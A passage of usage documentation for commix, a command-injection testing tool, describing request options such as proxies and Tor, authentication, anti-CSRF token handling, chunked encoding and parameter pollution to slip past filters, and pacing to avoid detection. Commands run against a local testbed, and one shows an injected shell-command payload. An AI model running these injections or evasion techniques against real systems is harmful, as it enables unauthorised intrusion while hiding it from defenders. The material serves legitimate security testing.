This option allows you to define multiple custom HTTP headers simultaneously by passing them as a single string, with each header separated by a newline character (`\n`). All specified headers will be included in every HTTP request sent by commix. This feature is particularly useful when testing scenarios require multiple headers for authentication, user simulation, proxy routing, or to meet specific application requirements. Ensure that each header follows the `Header-Name: value` format and that newline separation is correctly handled by your shell or scripting environment.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" \
--headers="Accept-Language: en-US\nUser-Agent: CustomAgent/1.0\nCache-Control: no-cache"
```

**PoC:** all three headers ride along on every request,
alongside the normal detection:

```text
GET /scenarios/regular/GET/classic.php?addr=127.0.0.1&NSAJ=... HTTP/1.1
Accept-Language: en-US
Cache-Control: no-cache
[08:34:06] [info] GET parameter 'addr' appears to be injectable via results-based classic command injection technique.
```

### Send a parameter twice, to be read differently
Switch: `--hpp`

A filter and the application behind it do not have to agree about which of two same-named parameters counts, and where they disagree that difference is the way past the filter: a value it accepts goes in the occurrence it inspects, and the payload goes in the one the application reads.

Which occurrence the application reads belongs to the platform serving the page, so commix takes it from the banner - last for PHP, Ruby and the servers usually in front of them, first for JSP, Tomcat and ColdFusion - and says which it chose.

```bash
python commix.py --url="http://commix-testbed/scenarios/filters/hpp.php?addr=127.0.0.1" --hpp
```

> [!NOTE]
> - It applies to ordinary GET and POST parameters. A JSON or XML body has no second occurrence to read, and is left alone.
> - A platform that joins same-named parameters rather than choosing between them (ASP/ASP.NET) is reported rather than worked around: the joined value arrives with the separator inside it, and a shell has no comment that can absorb one, so nothing sent that way would run.

### Route all traffic through a specified proxy
Option: `--proxy=PROXY`

This option routes every request commix sends through a proxy, given as `scheme://address:port`. The scheme says which kind of proxy it is - `http`, `https`, `socks4` or `socks5` - and `http` is assumed where none is given. A proxy is what lets you anonymize the traffic by hiding your original IP address, capture and log request/response data for analysis, bypass network restrictions such as firewalls or IP-based blocking, or read and edit every request in tools like Burp Suite or OWASP ZAP.

An `HTTP` proxy is named on each request. A `SOCKS` one is spoken by the socket underneath instead, so everything the run sends goes through it either way, and credentials given with [`--proxy-cred`](https://github.com/commixproject/commix/wiki/Usage#set-proxy-authentication-credentials) are carried by both.

> [!NOTE]
> - `SOCKS4` resolves names on this host rather than at the proxy, so the target's name is asked for in plain sight. commix says so once when that scheme is given; `socks5` resolves at the far end and does not.
> - An `https` proxy is reached over plain HTTP all the same - what it is sent, `--proxy-cred` included, travels to it unencrypted. commix says so once when that scheme is given.
> - A proxy given without a scheme is read as an `HTTP` one, and a scheme that is none of the four ends the run rather than being guessed at.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --proxy="http://127.0.0.1:8080"
```

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --proxy="socks5://127.0.0.1:1080"
```

### Enable sending requests over Tor
Switch: `--tor`

This option enables commix to route its HTTP requests through the Tor network, effectively concealing your real IP address and enhancing privacy during exploitation or testing. By anonymizing your traffic, it helps protect your identity and reduces the risk of detection or tracking by target systems.

> [!NOTE]
> - This option requires Tor service to be running.
> - Answers over Tor arrive later, so the delay the time-related techniques wait for is doubled, unless `--time-sec` was given. The results-based and file-based techniques read their answer rather than time it, and are not held back by that delay, except before a `--url-reload` reload.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --tor 
```

### Specify Tor proxy port
Option: `--tor-port=TOR_PORT`

This option allows you to override the default port used for Tor connections. It is particularly useful when your Tor service is configured to listen on a non-standard or custom port, ensuring that commix can correctly connect and route traffic through the Tor network without connectivity issues.

> [!NOTE]
> - It takes a port number, between 0 and 65535, and requires the `--tor` switch - nothing else reads it.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --tor --tor-port=9050
```

### Set the Tor proxy type
Option: `--tor-type=TYPE`

This option says what kind of proxy the local Tor service is reached through: `HTTP`, `SOCKS4` or `SOCKS5`.

> [!NOTE]
> - Tor's own default is SOCKS5 on port 9050, which is what commix uses unless told otherwise.
> - A type given here settles how `--tor-port` is understood, so the two are usually given together.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --tor --tor-type=SOCKS5
```

### Check that traffic goes through Tor
Switch: `--check-tor`

This switch asks a Tor-aware page whether the request arrived over the Tor network, and ends the run if it did not. Given without `--tor`, it answers the same question about whatever proxy is in use.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --tor --check-tor
```

### Specify login page URL 
Option: `--auth-url=AUTH_URL`

Specify the full URL of the login page to enable automated authentication before the exploitation process begins. This feature allows commix to handle authenticated sessions by automatically submitting the necessary login credentials, simulating a real user login. Upon successful authentication, commix captures and stores the relevant session data - such as access tokens, session cookies, or headers - which it then reuses throughout the scan to maintain an authenticated context. This option is particularly useful for targeting applications that restrict access to injection points behind a login wall.

> [!NOTE]
> - Use this in combination with `--auth-data`, to fully configure the login process.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" \
--auth-data="user=admin&pass=1234" \
--auth-url="http://commix-testbed/scenarios/stateful/login.php"
```

### Specify authentication data
Option: `--auth-data=AUTH_DATA`

This option specifies the authentication data to submit during the login process when interacting with targets that require user authentication. It typically consists of URL-encoded key-value pairs - such as a username and password - that are submitted as part of a `POST` request to the login form. This is essential for testing authenticated areas of an application, where session-based access is required to reach potential injection points.

> [!NOTE]
> - Combine with `--auth-url` to specify the login form’s URL.
> - Use `--cookie` to manually manage session persistence, if needed.
> - Some forms may use hidden tokens or CSRF protection; consider scripting or manual login capture if necessary.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" \
--auth-data="user=admin&pass=1234" \
--auth-url="http://commix-testbed/scenarios/stateful/login.php"
```

### Specify HTTP authentication type
Option: `--auth-type=AUTH_TYPE`

Specify the HTTP authentication scheme to use when accessing the target application. This option allows commix to handle protected resources that require HTTP-level authentication by automatically including the appropriate `Authorization` headers in each request. It is essential for exploiting targets that enforce access control via HTTP auth mechanisms.

**Αuthentication types:**
- `Basic`: Sends credentials encoded in `Base64` within the `Authorization` header.
- `Digest`: Uses a challenge-response mechanism for improved security over `Basic`.
- `Bearer`: Sends a token (such as a `JWT`) in the `Authorization` header for token-based authentication.
- `PKI`: Presents a client certificate while the connection is made, rather than sending anything in a header. Set with `--auth-file`, which implies this type.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1"  \
--auth-type="basic"  \
--auth-cred="username:password"
```

### Set HTTP authentication credentials
Option: `--auth-cred=AUTH_CREDENTIALS`

This option allows you to supply credentials for HTTP authentication in the format `username:password`. These credentials are used to authenticate against web servers that protect resources using supported HTTP authentication schemes such as `Basic` or `Digest` authentication. This is particularly useful when testing applications or endpoints that require access control at the HTTP level (e.g., `.htaccess`-protected directories).

> [!NOTE]
> - Use quotes if your password includes special characters.
> - Avoid using this option on shared systems or leaving it in shell history; use tools like `history -d` to remove sensitive entries.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --auth-cred="admin:password"
```

### Authenticate with a client certificate
Option: `--auth-file=AUTHFILE`

Some targets do not ask for credentials at all: they ask the client to prove who it is while the connection is being made, and answer nothing at all to one that cannot. There is no header to add for that and no challenge to answer, so it is not something `--auth-cred` can express.

This option takes a PEM file holding both the certificate and its private key, and presents it on every connection the run makes. Giving it is enough on its own - the authentication type follows from it, so `--auth-type` is not needed, though `--auth-type="pki"` may be given explicitly.

```bash
python commix.py --url="https://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --auth-file="/path/to/client.pem"
```

> [!NOTE]
> - The file must hold the certificate and the private key together, unencrypted. A file that is missing, or that is not a usable certificate, is reported before any request is sent.
> - The target's own certificate is not verified, as with every other request commix makes: proving who is asking says nothing about whether the target's certificate is one a scan should refuse to talk to.
> - `--auth-type="pki"` without `--auth-file` is refused, there being nothing to present.

### Set HTTP status code(s) to abort
Option: `--abort-code=ABORT_CODES`

This option specifies a comma-separated list of HTTP status codes that, if encountered during the scanning or exploitation process, will cause commix to immediately terminate execution. It is useful for preventing further interaction with the target when specific server-side errors, redirects, or access denials are encountered.

> [!NOTE]
> - By configuring this option, users can avoid triggering rate-limiting mechanisms, intrusion detection systems, or simply halt the scan upon detecting conditions that indicate failure or unintended behavior.
> - Use this option proactively when testing production environments or sensitive systems.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --abort-code="401,403"
```

**PoC (against a path the testbed does not serve):** the run ends where the code is met, rather than
testing a page that was never there:
```text
[critical] Aborting due to detected HTTP code '404'.
```

> [!NOTE]
> - The code is also matched against a redirect the answer was reached through (e.g. `--abort-code=302` stops a run whose session expired and is sent to a login page). The redirect is followed first, so the run stops on the answer it leads to; both are recorded.
> - The answer the run stops on is recorded in `-t` and `--har` like every other one, so a run that stops at its first answer still leaves a HAR file.
> - The requests sent apart from the rest - the timing samples of the time-related techniques and the `--auth-url` login - are checked against it as well.

### Set HTTP status code(s) to ignore
Option: `--ignore-code=IGNORE_CODES`

This option specifies a comma-separated list of HTTP status codes that commix should treat as non-fatal during scanning. When any of the specified status codes are encountered in server responses, commix will not interpret them as errors and will continue scanning normally. This is particularly useful when targeting applications that return unconventional status codes (e.g., `404` or `403`) as part of their normal behavior - even when injection points are accessible. 

It can be useful for:
- Bypassing soft-blocking or decoy responses.
- Testing applications with custom error-handling logic.
- Handling scenarios where valid responses are misrepresented by unusual status codes.

Only the codes given here are ignored. A code met during the scan is reported once, so the same warning is not repeated for every request, but it is not added to this list: an error seen in passing does not become one commix was asked to overlook.

```bash
python commix.py --url="http://commix-testbed/scenarios/stateful/error_codes.php?addr=127.0.0.1" --ignore-code=500
```

> [!NOTE]
> - Given more than once, every code is kept (`--ignore-code=401 --ignore-code=500`).
> - A `401` that is not ignored, and not a `Basic` or `Digest` challenge met on the first connection with no credentials given
>   (which goes on to the credentials step and its dictionary attack), is reported once and ends the run (a crawl goes on to its next target), whatever
>   scheme the target asks for; `--ignore-code=401` carries on without credentials.

### Force HTTPS usage
Switch: `--force-ssl`

This option forces commix to use HTTPS for all requests, regardless of whether the provided target URL begins with `http://`. When enabled, commix will automatically upgrade all connections to use SSL/TLS, ensuring that communication with the target server is encrypted.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --force-ssl
```

### Use chunked transfer encoding
Switch: `--chunked`

This option sends the POST data as an HTTP chunked transfer encoded body, splitting it into small chunks of random size, each carrying a random chunk extension. The chunks are chosen so that no single one of them holds a whole command or shell operator, and the request carries no `Content-Length` header.

Because the target puts the chunks back together before the application ever sees them, the data that reaches it is exactly what would have been sent otherwise. Only the way it travels changes, which makes this useful against a filter that inspects the body as one piece, or that skips a body whose length it was not told in advance.

> [!NOTE]
> - This option requires POST data, provided with `--data` or through a request file.
> - Persistent (Keep-Alive) connections are turned off while it is used, as they cannot carry a chunked body.

```bash
python commix.py --url="http://commix-testbed/scenarios/stateful/chunked.php" --data="addr=127.0.0.1" --chunked
```

### Load a proxy list from a file
Option: `--proxy-file=FILE`

This option reads a list of proxies, one per line, and sends the run's requests through them instead of through a single proxy. Each line takes the same form as `--proxy` accepts, credentials included.

> [!NOTE]
> - How often the proxy changes is set with `--proxy-freq`.
> - A proxy that cannot be reached is dropped from the list for the rest of the run.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --proxy-file="/tmp/proxies.txt"
```

> [!NOTE]
> - An entry that refuses the connection or cannot be reached is replaced by the next untried one, within `--retries` (verified with HTTP proxies; HTTPS and SOCKS proxies not yet).
> - Each proxy is sent its own credentials only, including the one a tunnelled HTTPS request moves on to.

### Set how often the proxy changes
Option: `--proxy-freq=NUM`

This option sets how many requests are sent through one proxy from the list given with `--proxy-file` before the next one is used.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --proxy-file="/tmp/proxies.txt" --proxy-freq=10
```

### Set proxy authentication credentials
Option: `--proxy-cred=NAME:PASSWORD`

This option gives the credentials a proxy asks for, for a proxy named with `--proxy` that carries none of its own.

> [!NOTE]
> - The credentials go with every request the proxy carries, including those time-based detection sends without a
>   payload to measure how fast the target answers.

```bash
python commix.py \
  --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" \
  --proxy="http://127.0.0.1:8080" --proxy-cred="admin:password"
```

### Ignore system proxy settings
Switch: `--ignore-proxy`

This option ignores any system or environment proxy settings and connects directly to the target server. It ensures that commix bypasses all configured proxies, establishing a direct network connection.

> [!NOTE]
> - It cannot be combined with `--proxy` or with `--tor`, both of which set a proxy this switch
>   would then discard. Either is refused before the run starts rather than left to cancel out.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --ignore-proxy
```

### Ignore HTTP redirects during scanning
Switch: `--ignore-redirects`

This option disables automatic following of HTTP redirects during the scanning process. When enabled, commix will stop after receiving redirect responses (such as HTTP `3xx` status codes) instead of automatically following the `Location` header to the next URL.

> [!NOTE]
> - By default, commix follows redirects to ensure seamless scanning through multi-step workflows.
> - Use this option to gain finer control over response analysis and scanning logic.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --ignore-redirects
```

> [!NOTE]
> - A redirect that is not followed - this switch, or the question answered `N` - is read as the answer, its body included.
> - A redirect that ends on a page answering with an error status moves the run there only when that page is on the
>   target's own host, is not reached over plain HTTP from an HTTPS target, and is within `--scope`. Anywhere else, the
>   run stays on the address it was given, and the cookie, credentials and headers given for it are not sent on.

### Ignore connection timeouts
Switch: `--ignore-timeouts`

During the tests, a request the target does not answer in time is sent again as many times as `--retries` allows, and then skipped. This switch skips it at once, without sending it again, which suits a target that answers slowly or unevenly rather than one that is unreachable.

> [!NOTE]
> - How many requests were dropped this way is said once, at the end of the run.
> - A timeout on the first connection to the target still ends the run, with or without this switch.
> - A request skipped this way is not read as a delay by a time-based technique: the time it took is the timeout's own length, not the target's, and no result is taken from it.
> - Fifteen requests in a row that the target does not answer in time make commix ask whether to go on, with `[y/N]`; a batch run answers no and skips the target. Any answer from the target starts the count again, and the question is asked once per target; with `--crawl`, each crawled URL is a target of its own. Requests whose lateness is expected are not counted: those of the time-related techniques (time-based and tempfile-based), whose own delay is what they measure, out-of-band payloads, bind or reverse shell connections, and links `--crawl` could not fetch while looking for targets.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --ignore-timeouts
```

### Randomly change the value of given parameters
Option: `--randomize=PARAMS`

This option gives a fresh random value to the named parameters on every request, which is what a target expects of an identifier, a nonce or a counter it will not accept twice. The value keeps the shape of the one it replaces: a number stays a number of the same length, a word stays a word.

> [!IMPORTANT]
> - A randomized parameter is never itself tested, since a payload placed in it would be rewritten by the next request.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --randomize="req_id"
```

> [!NOTE]
> - JSON, XML and multipart fields are refreshed too. The values to draw from can be listed: `--randomize="id=1,2,3;page=a,b"`.

### Retry a request on matching content
Option: `--retry-on=REGEXP`

This option names what an unusable answer looks like, as a regular expression. A response matching it is not read as a result: the request is sent again, up to the number of retries the run allows.

Every request is covered, including the two samples the page stability check compares - otherwise an answer saying nothing ran would set aside the very part of the page a result is read from. Where the retries run out on an answer that still matches, that is said once, and the page is read from there on as the target's own.

Anchor the expression to where the answer is printed rather than to its words alone. A page that explains itself carries those words in its prose as well, and an expression matching those matches every response - including the ones that ran the command.

```bash
python commix.py --url="http://commix-testbed/scenarios/stateful/flaky.php?addr=127.0.0.1" --retry-on="<b>Service temporarily"
```

> [!NOTE]
> - A page served with an error status (e.g. `403`, `429`) is matched as well.

### Process the request on its way out, and the response on its way back
Options: `--preprocess=SCRIPT`, `--postprocess=SCRIPT`

A tamper script is handed the payload and hands one back, which is the right shape for what is done *to* a payload and the wrong one for everything done *around* it. These two options cover the rest: `--preprocess` is given the whole request before it is sent, and `--postprocess` is given the whole answer before anything reads it.

Each option takes one or more `.py` files, by comma. A preprocess script defines `preprocess(req)` and is handed the request object itself - so it can change the URL, the body and the headers together. A postprocess script defines `postprocess(page, headers, code)` and returns the three of them.

**`--preprocess` — signing, checksums, envelopes on the way out.** The script runs last, after everything commix does to the request, so what it is handed is the request as commix would otherwise have sent it - which is what makes signing it again possible:

```python
import hashlib

def preprocess(req):
    body = req.data or b""
    req.add_unredirected_header("X-Body-Sha256", hashlib.sha256(body).hexdigest())
```

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/POST/classic.php" --data="addr=1" --preprocess=sign.py
```

**`--postprocess` — unwrapping what the answer arrives in.** The script runs before anything reads the response, and what it returns is what the whole run works from: the page every check compares, and the body every part of commix reads. So an answer unwrapped here is unwrapped for detection and for the extracted output alike, not merely where it is printed.

That matters when the wrapper is what hides the result. A target that returns its command output base64-encoded inside a JSON envelope is reported as not injectable, because commix cannot find anything of its own in that. Decoded first, the same target is found:

```python
import base64, json

def postprocess(page, headers, code):
    try:
        wrapped = json.loads(page)
        return base64.b64decode(wrapped["b64"]).decode("utf-8", "replace"), headers, code
    except Exception:
        return page, headers, code
```

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --postprocess=unwrap.py
```

> [!NOTE]
> - The scripts are read and checked before the first target is touched, so one that does not exist, is not a `.py` file, or does not define the function it has to, is reported straight away rather than mid-run.
> - A script that raises is reported by name along with what it raised, rather than as a traceback.
> - `headers` may be returned as a plain dictionary; it is turned back into headers for whatever reads them afterwards. A `page` returned as bytes is decoded.
> - These run for every request the run makes, including the ones sent before any payload - so a script has to cope with an ordinary response as well as an injected one.

### Visit a safe URL during testing
Option: `--safe-url=URL`

A target that logs out, locks an account or expires a token after so many odd-looking requests sees an ordinary one in between them when this option is given. The URL named here is visited every so many requests, and nothing is read from it.

> [!NOTE]
> - How often it is visited is set with `--safe-freq`.
> - Where the safe request needs a body, use `--safe-post`; where it needs more than that, `--safe-req`.
> - The visit carries what the session is held by - the cookie, the `User-Agent`, the referer - and none of what a test carries: no anti-CSRF token, no randomised parameters, and nothing an evasion turned on, so it is not the one request in the run that stands out.

```bash
python commix.py \
  --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" \
  --safe-url="http://commix-testbed/index.php" --safe-freq=5
```

### Send POST data to the safe URL
Option: `--safe-post=DATA`

This option gives the body sent to the URL named with `--safe-url`, for a page that keeps a session alive only when it is posted to.

```bash
python commix.py \
  --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" \
  --safe-url="http://commix-testbed/scenarios/stateful/login.php" \
  --safe-post="user=admin&pass=admin" --safe-freq=5
```

### Load the safe request from a file
Option: `--safe-req=FILE`

This option does what `--safe-url` does, for a safe request that cannot be written as a URL and a body alone. The file holds a raw HTTP request of the kind a proxy writes out.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --safe-req="/tmp/safe.txt" --safe-freq=5 --technique=r
```

**PoC:** with a local file holding a raw `GET /index.php` request, commix visits it periodically while it finds the same injection point - the run costs more requests than a plain one (8 rather than 7) because of the interleaved visit (`--technique=r` restricts the run to one technique, which is what makes the request count comparable):
```text
Identified the following injection point(s) with a total of 8 HTTP(S) requests:
Parameter: addr (GET)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: 127.0.0.1;echo TYOSXV$((91+75))$(echo TYOSXV)TYOSXV;
```

### Set how often the safe URL is visited
Option: `--safe-freq=NUM`

This option sets how many of the run's own requests are sent between visits to the safe URL.

```bash
python commix.py \
  --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" \
  --safe-url="http://commix-testbed/index.php" --safe-freq=5
```

**PoC:** the run proceeds exactly as a plain one, visiting `index.php` alongside the target every five requests:
```text
[info] Testing connection to the target URL.
[info] Checking whether some kind of WAF/IPS is protecting the target.
[info] Heuristic (basic) test shows that GET parameter 'addr' might be injectable (identified Command shell type: 'POSIX').
[info] GET parameter 'addr' appears to be injectable via results-based classic command injection technique.
```

### Set the parameter holding the anti-CSRF token
Option: `--csrf-token=PARAM`

A target that checks an anti-CSRF token rejects every payload before it reaches a shell, and the rejection looks exactly like a parameter that is not injectable. This option names the parameter the token travels in: the token is fetched again before each request and written into the one about to be sent, wherever that parameter lives - the query string, the body, a header of its own, or the cookie.

> [!NOTE]
> - Where the option is not given, a parameter whose name looks like a token's is noticed and offered.
> - The page the token is read from is the target itself, as given and without any payload, unless `--csrf-url` says otherwise.
> - A name that the request does not carry - in the query, the body, a cookie or a header - is refused before anything is sent, since no request would ever carry a fresh token.

```bash
python commix.py --url="http://commix-testbed/scenarios/stateful/csrf.php" --data="addr=127.0.0.1&csrf_token=aaaa" --csrf-token="csrf_token"
```

**PoC (`--technique=rbt`, to stay clear of a
file-based bug noted below):** the token is re-read from the page before every request, and `addr`
is confirmed injectable:
```text
[info] Ignoring the parameter 'csrf_token' that appears to hold anti-CSRF token 'aaaa'.
[info] POST parameter 'addr' appears to be injectable via results-based classic command injection technique.
[info] POST parameter 'addr' appears to be injectable via boolean-based blind command injection technique.
[info] POST parameter 'addr' appears to be injectable via time-based blind command injection technique.
```

> [!IMPORTANT]
> - Leaving the default technique set (`rbtf`) on this scenario currently aborts the run before it
>   reaches a verdict: once the file-based technique starts probing for a writable directory, that
>   probe's own request (to a page with no form on it at all) is run through the same anti-CSRF
>   lookup as the real target, fails to find the token there, and ends the whole run with
>   `[critical] The anti-CSRF token 'csrf_token' cannot be found at 'http://localhost:8081/'.` -
>   discarding the three techniques already confirmed. Skipping the file-based technique, as above,
>   avoids it.

> [!NOTE]
> - The token is also refreshed where it travels in a header (e.g. `-H "X-CSRF-Token: ..."`) or in a JSON body. Under `--batch` the offer to refresh a parameter that looks like a token is answered by `--answers` (no by default).

### Set the page the anti-CSRF token is read from
Option: `--csrf-url=URL`

This option names the page visited to pick up a fresh anti-CSRF token, for a target that hands it out somewhere other than the page under test.

```bash
python commix.py \
  --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" \
  --csrf-token="csrf_token" --csrf-url="http://commix-testbed/scenarios/stateful/token.php"
```

**PoC:** `stateful/token.php` answers `POST` only - a plain
`GET` visit (what this option alone sends it) gets back `{"error":"POST only"}`, so no token is
found and commix names the page it looked at. Pair this with `--csrf-method=POST` below to actually
fetch one:
```text
[critical] The anti-CSRF token 'csrf_token' cannot be found at 'http://localhost:8081/scenarios/stateful/token.php'.
```

### Set the method used for the anti-CSRF token page
Option: `--csrf-method=METHOD`

This option sets the HTTP method used when visiting the page named with `--csrf-url`, for a token that is handed out only in answer to something other than a `GET`.

```bash
python commix.py \
  --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" \
  --csrf-token="csrf_token" \
  --csrf-url="http://commix-testbed/scenarios/stateful/token.php" --csrf-method=POST
```

**PoC:** fetched with `POST` this time, the page mints and
returns a token, and `addr` is confirmed injectable via all four techniques - with `--csrf-url` given,
the token is always re-fetched from this same page, regardless of which request triggered the fetch,
which is also what keeps this run clear of the file-based bug noted under `--csrf-token` above:
```text
[debug] Using '9a1e3c1fcb2bf6c0a8c3b105275c9173' as the value of the anti-CSRF token 'csrf_token'.
[info] GET parameter 'addr' appears to be injectable via results-based classic command injection technique.
```

### Set the data sent to the anti-CSRF token page
Option: `--csrf-data=DATA`

This option gives the body sent to the page named with `--csrf-url`, for a token handed out only when something is posted to it.

```bash
python commix.py \
  --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" \
  --csrf-token="csrf_token" \
  --csrf-url="http://commix-testbed/scenarios/stateful/token.php" \
  --csrf-method=POST --csrf-data="scope=addr"
```

**PoC:** the `scope` field rides along in the body posted
to the token page (the page reads it back into its JSON, though the token itself does not depend
on it), and `addr` is confirmed injectable the same way as above:
```text
[debug] Using '970b3f98d1ce7c4c2fa496bf44036289' as the value of the anti-CSRF token 'csrf_token'.
[info] GET parameter 'addr' appears to be injectable via results-based classic command injection technique.
```

### Set the retries for anti-CSRF token retrieval
Option: `--csrf-retries=NUM`

This option sets how many times the token page is asked again when no token can be found on it. The default is `0`, which asks once.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --csrf-token="user_token" --csrf-retries=3
```

**PoC:** with no token ever on the page, commix retries three times before giving up, warning on each attempt:
```text
[warning] Unable to find the anti-CSRF token 'user_token' at 'http://localhost:8081/scenarios/regular/GET/classic.php?addr=127.0.0.1'. Retrying the request.
[warning] Unable to find the anti-CSRF token 'user_token' at 'http://localhost:8081/scenarios/regular/GET/classic.php?addr=127.0.0.1'. Retrying the request.
[warning] Unable to find the anti-CSRF token 'user_token' at 'http://localhost:8081/scenarios/regular/GET/classic.php?addr=127.0.0.1'. Retrying the request.
[critical] The anti-CSRF token 'user_token' cannot be found at '...'. You can try to re-run by providing a valid value for the option '--csrf-url'.
```

### Skip URL encoding of payload data
Switch: `--skip-urlencode`

Payload data is percent-encoded before it is sent, so that the characters a shell needs survive the carrier they travel in. This switch sends it as it stands, which suits a target that reads the value without decoding it first.

```bash
python commix.py --url="http://commix-testbed/scenarios/stateful/unencoded.php?addr=127.0.0.1" --skip-urlencode --tamper=space2ifs
```

**PoC:** the raw request line shows shell metacharacters
(`|`, brackets) sent as literal characters rather than percent-encoded - except the space, which
stays `%20` regardless, since a literal space cannot sit inside an HTTP request line in the first
place. This scenario's own handler never decodes `%20` back into one, so `--tamper=space2ifs` is
needed alongside `--skip-urlencode` to reach it at all - without it, every payload's command name
arrives glued to a literal `%20` and fails to run:
```text
GET /scenarios/stateful/unencoded.php?addr=GUZ;echo${IFS}UUXZCS... HTTP/1.1
[info] GET parameter 'addr' appears to be injectable via results-based classic command injection technique.
```

> [!NOTE]
> - On a URL-encoded form the payloads go unencoded while the form's Content-Type is kept; commix says so once, since the target's form parser then reads a payload's `&`, `+` or `%` as its own.
> - In a query string the same holds: the target decodes it as written, so a payload's `+` arrives as a space and its `&` or `%` as the query's own. commix says so once per target.

### Skip safe encoding of payload data for SOAP/XML
Switch: `--skip-xmlencode`

Payload data placed in a SOAP or XML body is encoded for the document, so that a character the payload needs does not end the element it sits in. This switch sends it as it stands, for a target that reads the body as text rather than as a document.

```bash
python commix.py \
  --url="http://commix-testbed/scenarios/regular/POST/classic_xml.php" \
  --data="<?xml version=\"1.0\"?><root><addr>1</addr></root>" --skip-xmlencode
```

> The target here is `classic_xml.php`, not the plain `classic.php` the example originally named - only the former actually parses a SOAP/XML body, so it is the one that demonstrates the switch.

**PoC:** commix recognises the XML body, asks to process it (answered by `--batch`), and finds the `addr` element injectable:
```text
XML/SOAP data found in POST body. Do you want to process it? [Y/n] Y
[info] Setting POST SOAP/XML parameter 'addr' for tests.
[info] POST SOAP/XML parameter 'addr' appears to be injectable via results-based classic command injection technique.
```

### Set connection timeout
Option: `--timeout=SECONDS`

This option sets the maximum time in seconds, that commix will wait for a response from the server before timing out. By default, the timeout is set to `30` seconds. Setting this appropriately ensures commix does not hang indefinitely or abort too early due to minor delays in the server response. 

It can be useful when dealing with:
- Slow or high-latency servers: Increase the timeout to prevent premature connection termination.
- Unresponsive or rate-limited targets: Fine-tune the timeout to balance scan reliability and speed.
- Burp Suite or proxy delays: Accommodate additional processing time when routing through intercepting proxies.

A wait of less than three seconds is raised to three, and the run says which value it used instead. Under that, a target that is merely slow cannot be told from one that is not answering at all, and what gets reported is a parameter that is not injectable for a reason that was never the target's. Above that floor the value is read as it was given, fractions included - `--timeout=7.5` waits seven and a half seconds.

> [!NOTE]
> - Short timeouts may cause false negatives on slow or heavily loaded servers. Adjust accordingly.
> - A negative wait is refused rather than raised, since nothing can be read from it.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --timeout=10
```

**PoC:** a wait too short to believe an answer from is raised rather than refused, and named when it is:
```text
[08:42:20] [warning] The value of the '--timeout' option is too low to tell a slow target from one that is not answering, so '3' is used instead.
```

### Set number of retry failed connection attempts
Option: `--retries=NUM`

This option sets how many times commix sends a request again when that request was not answered (default is `3`): a connection the target dropped, a timeout during the tests, or a gateway error (`502`, `503`, `504`). The count is per request. A `500` is the target's own answer and is not sent again, so a payload that makes the page fail runs once; neither is a request whose page arrived cut short, which is read as far as it arrived. A request that keeps timing out is skipped once the retries are spent, and the run carries on.

It can be useful with:
- Intermittent connectivity.
- Unstable or rate-limited web servers.
- Proxies that occasionally drop connections.

Where several targets are being tested at once, with `-m`, `-l` or piped `stdin`, a target that does not answer is tried once rather than three times, so that one unreachable host does not hold up the others. Providing this option keeps the number given here for every target.

> [!NOTE]
> - Use in combination with `--timeout` to fine-tune network robustness.
> - Higher retry counts increase reliability but may slow down scanning on consistently failing hosts.
> - Setting `--retries=0` disables retrying entirely, which is useful for quick scans against stable targets.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --retries=5
```

### Set delay between HTTP requests
Option: `--delay=SECONDS`

This option adds a specified delay in seconds, between each HTTP request sent during the scanning process. Introducing this delay slows down the testing pace, helping to reduce the risk of triggering rate-limiting mechanisms, Web Application Firewalls (WAFs), or other security mechanisms. By pacing requests more discreetly, this option helps evade automated defenses and makes the scan less likely to be detected or blocked.

